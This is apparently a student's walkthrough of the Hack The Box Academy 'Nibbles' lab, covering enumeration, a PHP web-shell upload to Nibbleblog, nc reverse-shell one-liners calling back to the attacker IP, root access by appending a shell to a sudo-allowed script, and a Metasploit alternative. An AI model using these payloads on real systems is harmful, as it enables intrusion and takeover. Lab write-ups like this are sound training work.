# Nibbles: Enumeration

> Run an nmap script scan on the target. What is the Apache version running on the server? (answer format: X.X.XX)

First, we scan the IP address using the `-sV` flag for service version detection, and `--open` argument to scan only the open ports.Additionally, `-oA` just saves the result into three different output formats. Executing `ls -l` shows us these resulting formats.

```bash
nmap -sV --open -oA nibbles_init_scan 10.129.200.170
```

```bash
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-04-12 05:02 CDT
Nmap scan report for 10.129.200.170
Host is up (0.23s latency).
Not shown: 998 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.2 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd <redacted> ((Ubuntu))
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 13.09 seconds
```

```bash
[eu-academy-4]─[10.10.14.214]─[htb-ac-2130337@htb-cz7g4ya9ee-htb-cloud-com]─[~]
└──╼ [★]$ ls -l
total 56
...
-rw-r--r-- 1 htb-ac-2130337 htb-ac-2130337  431 Apr 12 05:02 nibbles_init_scan.gnmap
-rw-r--r-- 1 htb-ac-2130337 htb-ac-2130337  624 Apr 12 05:02 nibbles_init_scan.nmap
-rw-r--r-- 1 htb-ac-2130337 htb-ac-2130337 9576 Apr 12 05:02 nibbles_init_scan.xml
...
```

---

# Nibbles: Web Footprinting

From the results, we can tell that it is running a website. Entering this in firefox, we will be directed to a simple website that simply displays `Hello World`. However, checking the site's code, we will see this comment:

```html
<b>Hello world!</b>
<!-- /nibbleblog/ directory. Nothing interesting here! -->
```

Entering this on the website (`http://<ip-add>/nibbleblog/`), we will get redirected to a blog-like website with no posts. In this case, if we want to dig more, we have to discover other directories using gobuster (or dirbuster, whatever your preference is).

```bash
gobuster dir -u http://<ip-add>/nibbleblog/ --wordlist /usr/share/seclists/Discovery/Web-Content/common.txt
```

It should give us this output:

```bash
===============================================================
Gobuster v3.6
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://10.129.200.170/nibbleblog/
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/seclists/Discovery/Web-Content/common.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.6
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
...
/README               (Status: 200) [Size: 4628]
/admin                (Status: 301) [Size: 327] [--> http://10.129.200.170/nibbleblog/admin/]
/admin.php            (Status: 200) [Size: 1401]
/content              (Status: 301) [Size: 329] [--> http://10.129.200.170/nibbleblog/content/]
/index.php            (Status: 200) [Size: 2987]
/languages            (Status: 301) [Size: 331] [--> http://10.129.200.170/nibbleblog/languages/]
/plugins              (Status: 301) [Size: 329] [--> http://10.129.200.170/nibbleblog/plugins/]
/themes               (Status: 301) [Size: 328] [--> http://10.129.200.170/nibbleblog/themes/]
Progress: 4723 / 4724 (99.98%)
===============================================================
Finished
===============================================================
```

I started by accessing README. This gives some additional information about the blog, such as version, dependencies, and others. Next, I went to the admin page. Unfortunately, I wasn't able to find any commented login information.

I then checked the `/content` directory, and I was able to access three folders: `/public`, `/private`, and `/tmp`. I first went to `/private`, where I was able to find an xml file of users (`users.xml`). There, I saw an admin user, and a blacklisted user. Unfortunately, no password was given. I was also able to access the `config.xml` file. Digging through the file, we can also guess the password from its content. This gave me access to the admin page.

In the `/public` directory, I was able to access `/comments`, `/pages`, `/posts`, and `/uploads`. The first three folders had no content, while the uploads only have three images. These might be used later, although I am not sure for now. Future me will comment later if I used it.

---

# Nibbles: Initial Foothold

> Gain a foothold on the target and submit the user.txt flag

Let's check if we can upload a file and use Remote Code Execution (RCE). First, let's save a php code, and upload it to the website. Go to the Plugins section, click configure under My image, then upload the shell.

```bash
┌─[eu-academy-4]─[10.10.14.214]─[htb-ac-2130337@htb-cz7g4ya9ee-htb-cloud-com]─[~]
└──╼ [★]$ echo "<?php system('id'); ?>" >> shell.php
┌─[eu-academy-4]─[10.10.14.214]─[htb-ac-2130337@htb-cz7g4ya9ee-htb-cloud-com]─[~]
└──╼ [★]$ ls -l
total 60
...
-rw-r--r-- 1 htb-ac-2130337 htb-ac-2130337   23 Apr 12 05:58 shell.php
...
```

It shows this output on top of the website:

```html
Warning: imagesx() expects parameter 1 to be resource, boolean given in
/var/www/html/nibbleblog/admin/kernel/helpers/resize.class.php on line 26
Warning: imagesy() expects parameter 1 to be resource, boolean given in
/var/www/html/nibbleblog/admin/kernel/helpers/resize.class.php on line 27
Warning: imagecreatetruecolor(): Invalid image dimensions in
/var/www/html/nibbleblog/admin/kernel/helpers/resize.class.php on line 117
Warning: imagecopyresampled() expects parameter 1 to be resource, boolean given
in /var/www/html/nibbleblog/admin/kernel/helpers/resize.class.php on line 118
Warning: imagejpeg() expects parameter 1 to be resource, boolean given in
/var/www/html/nibbleblog/admin/kernel/helpers/resize.class.php on line 43
Warning: imagedestroy() expects parameter 1 to be resource, boolean given in
/var/www/html/nibbleblog/admin/kernel/helpers/resize.class.php on line 80
```

Now, let's check the images directory from one of the directories we've scanned earlier! Under the `/private` folder is a subdirectory named `/plugins`, which contains a folder named `/my_image`. Checking this directory, we can see two files: `db.xml` and `image.php`. Clicking `image.php` gives us this output:

```bash
uid=1001(nibbler) gid=1001(nibbler) groups=1001(nibbler)
```

Which tells us that it executes codes! Let's now check what reverse shells can we execute. In the module, this reverse shell is given:

```bash
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <ATTACKING IP> <LISTENING PORT> >/tmp/f
```

Before saving this to a file, let us first check our IP address:

```bash
[eu-academy-4]─[10.10.14.214]─[htb-ac-2130337@htb-cz7g4ya9ee-htb-cloud-com]─[~]
└──╼ [★]$ ifconfig
ens3: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500
        inet 148.113.59.61  netmask 255.255.255.255  broadcast 148.113.59.61
        inet6 fe80::f816:3eff:fe9a:b28a  prefixlen 64  scopeid 0x20<link>
        inet6 2402:1f00:8303::2fc  prefixlen 128  scopeid 0x0<global>
        ether fa:16:3e:9a:b2:8a  txqueuelen 1000  (Ethernet)
        RX packets 300616  bytes 113192451 (107.9 MiB)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 236569  bytes 477770351 (455.6 MiB)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0

lo: flags=73<UP,LOOPBACK,RUNNING>  mtu 65536
        inet 127.0.0.1  netmask 255.0.0.0
        inet6 ::1  prefixlen 128  scopeid 0x10<host>
        loop  txqueuelen 1000  (Local Loopback)
        RX packets 441329  bytes 483488147 (461.0 MiB)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 441329  bytes 483488147 (461.0 MiB)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0

lxcbr0: flags=4099<UP,BROADCAST,MULTICAST>  mtu 1500
        inet 10.0.3.1  netmask 255.255.255.0  broadcast 10.0.3.255
        ether 00:16:3e:00:00:00  txqueuelen 1000  (Ethernet)
        RX packets 0  bytes 0 (0.0 B)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 0  bytes 0 (0.0 B)
        TX errors 0  dropped 34 overruns 0  carrier 0  collisions 0

tun0: flags=4305<UP,POINTOPOINT,RUNNING,NOARP,MULTICAST>  mtu 1500
        inet 10.10.14.214  netmask 255.255.254.0  destination 10.10.14.214
        inet6 dead:beef:2::10d4  prefixlen 64  scopeid 0x0<global>
        inet6 fe80::400d:7d18:d87f:7461  prefixlen 64  scopeid 0x20<link>
        unspec 00-00-00-00-00-00-00-00-00-00-00-00-00-00-00-00  txqueuelen 500  (UNSPEC)
        RX packets 15891  bytes 5597737 (5.3 MiB)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 16169  bytes 1996090 (1.9 MiB)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0
```

Here, we will use the IP address on `tun0`.

```php
<?php system ("rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.214 9443 >/tmp/f"); ?>
```

> If I'm not mistaken, we can define any port here(?)

Let's not forget to first run netcat before uploading and activating the file!

```bash
nc -lvnp 9443
```

```bash
listening on [any] 9443 ...
connect to [10.10.14.214] from (UNKNOWN) [10.129.200.170] 60956
/bin/sh: 0: can't access tty; job control turned off
$ whoami
nibbler
```

```bash
$ cd home
$ ls -la
total 12
drwxr-xr-x  3 root    root    4096 Dec 10  2017 .
drwxr-xr-x 23 root    root    4096 Mar 12  2024 ..
drwxr-xr-x  3 nibbler nibbler 4096 Mar 12  2021 nibbler
$ cd nibbler
$ ls -la
total 20
drwxr-xr-x 3 nibbler nibbler 4096 Mar 12  2021 .
drwxr-xr-x 3 root    root    4096 Dec 10  2017 ..
-rw------- 1 nibbler nibbler    0 Dec 29  2017 .bash_history
drwxrwxr-x 2 nibbler nibbler 4096 Dec 10  2017 .nano
-r-------- 1 nibbler nibbler 1855 Dec 10  2017 personal.zip
-r-------- 1 nibbler nibbler   33 Mar 12  2021 user.txt
$ cat user.txt
<content>
```

---

# Nibbles: Privilege Escalation

> Escalate privileges and submit the root.txt flag.

After gaining access to the remote user, we can now escalate our privileges. From the user's directory, let's unzip the `personal.zip` file.

```bash
unzip personal.zip
```

```bash
$ unzip personal.zip
Archive:  personal.zip
   creating: personal/
   creating: personal/stuff/
  inflating: personal/stuff/monitor.sh
```

I tried executing `monitor.sh`, but it failed. Let's try executing `LinEnum.sh` by first downloading [it](https://github.com/rebootuser/LinEnum/blob/master/LinEnum.sh), and starting a python server from our pwnbox so our remote target can download it via `wget`.

```bash
┌─[eu-academy-4]─[10.10.14.214]─[htb-ac-2130337@htb-cz7g4ya9ee-htb-cloud-com]─[~]
└──╼ [★]$ sudo python -m http.server 8080
Serving HTTP on 0.0.0.0 port 8080 (http://0.0.0.0:8080/) ...
```

```bash
$ wget http://10.10.14.214:8080/Downloads/LinEnum.sh
--2026-04-12 07:31:52--  http://10.10.14.214:8080/Downloads/LinEnum.sh
Connecting to 10.10.14.214:8080... connected.
HTTP request sent, awaiting response... 200 OK
Length: 46631 (46K) [text/x-sh]
Saving to: 'LinEnum.sh'

     0K .......... .......... .......... .......... .....     100%  100K=0.5s

2026-04-12 07:31:53 (100 KB/s) - 'LinEnum.sh' saved [46631/46631]
```

This shows us that we can execute `/personal/stuff/monitor.sh` as sudo without any password.

```bash
[+] We can sudo without supplying a password!
Matching Defaults entries for nibbler on Nibbles:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User nibbler may run the following commands on Nibbles:
    (root) NOPASSWD: /home/nibbler/personal/stuff/monitor.sh


[+] Possible sudo pwnage!
/home/nibbler/personal/stuff/monitor.sh
```

First, we have to append a reverse shell command in this file:

> Note: Make sure you are in `/personal/stuff` folder!

```bash
echo 'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.2 8443 >/tmp/f' | tee -a monitor.sh
```

On our pwnbox:

```bash
┌─[eu-academy-4]─[10.10.14.214]─[htb-ac-2130337@htb-cz7g4ya9ee-htb-cloud-com]─[~]
└──╼ [★]$ nc -lvnp 8443
listening on [any] 8443 ...
connect to [10.10.14.214] from (UNKNOWN) [10.129.200.170] 57942
/bin/sh: 0: can't access tty; job control turned off
# whoami
root
```

```bash
# cd /
# cd root
# ls -la
total 28
drwx------  4 root root 4096 Mar 12  2021 .
drwxr-xr-x 23 root root 4096 Mar 12  2024 ..
-rw-------  1 root root    0 Dec 29  2017 .bash_history
-rw-r--r--  1 root root 3106 Oct 22  2015 .bashrc
drwx------  2 root root 4096 Dec 10  2017 .cache
drwxr-xr-x  2 root root 4096 Dec 10  2017 .nano
-rw-r--r--  1 root root  148 Aug 17  2015 .profile
-rwx------  1 root root   33 Mar 12  2021 root.txt
# cat root.txt
<content>
```

---

# Nibbles (Alt Method): Metasploit

Another possible way of gaining access to the target is via Metasploit.

```bash
msfconsole
```

```bash
[msf](Jobs:0 Agents:0) >> search nibbleblog

Matching Modules
================

   #  Name                                       Disclosure Date  Rank       Check  Description
   -  ----                                       ---------------  ----       -----  -----------
   0  exploit/multi/http/nibbleblog_file_upload  2015-09-01       excellent  Yes    Nibbleblog File Upload Vulnerability


Interact with a module by name or index. For example info 0, use 0 or use exploit/multi/http/nibbleblog_file_upload
```

Let's use this exploit by executing `use 0`:

```bash
[msf](Jobs:0 Agents:0) >> use 0
[*] No payload configured, defaulting to php/meterpreter/reverse_tcp
[msf](Jobs:0 Agents:0) exploit(multi/http/nibbleblog_file_upload) >>
```

Then, let's set LHOST to our IP address, and RHOST as the target's IP.

```bash
View the full module info with the info, or info -d command.

[msf](Jobs:0 Agents:0) exploit(multi/http/nibbleblog_file_upload) >> set LHOST 10.10.14.214
LHOST => 10.10.14.214
[msf](Jobs:0 Agents:0) exploit(multi/http/nibbleblog_file_upload) >> set RHOST 10.129.200.170
RHOST => 10.129.200.170
```

Configure the username, password, and targeturi.

```bash
[msf](Jobs:0 Agents:0) exploit(multi/http/nibbleblog_file_upload) >> set username admin
username => admin
[msf](Jobs:0 Agents:0) exploit(multi/http/nibbleblog_file_upload) >> set password nibbles
password => nibbles
[msf](Jobs:0 Agents:0) exploit(multi/http/nibbleblog_file_upload) >> set targeturi nibbleblog
targeturi => nibbleblog
```

Lastly, let's set our payload.

```bash
[msf](Jobs:0 Agents:0) exploit(multi/http/nibbleblog_file_upload) >> set payload generic/shell_reverse_tcp
payload => generic/shell_reverse_tcp
```
